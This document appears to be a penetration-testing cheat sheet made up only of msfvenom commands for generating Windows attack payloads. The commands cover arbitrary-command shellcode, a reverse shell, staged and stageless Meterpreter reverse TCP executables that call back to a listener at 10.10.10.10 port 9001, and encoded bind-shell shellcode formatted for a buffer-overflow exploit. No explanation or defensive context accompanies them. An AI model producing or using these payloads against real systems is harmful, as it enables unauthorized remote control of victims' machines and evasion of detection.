```
msfvenom --platform windows --arch x64 \ -p windows/x64/exec CMD=<command> \ -b '\x00\x0A\x0D' \ -f raw \ -o calc.bin
```

```
msfvenom --platform windows --arch x64 \ -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT \ -b '\x00\x0A\x0D' \ -f raw \ -o reverse.bin
```

```Staged TCP
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.10 LPORT=9001 -f exe -o reverse.exe
```

```Stagless TCP
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.10.10 LPORT=9001 -f exe -o reverse.exe
```

```BOF Shellcode 
msfvenom -a x86 --platform Windows -p windows/shell/bind_tcp -e x86/shikata_ga_nai -b '' -f python -v notBuf -o shellcode
```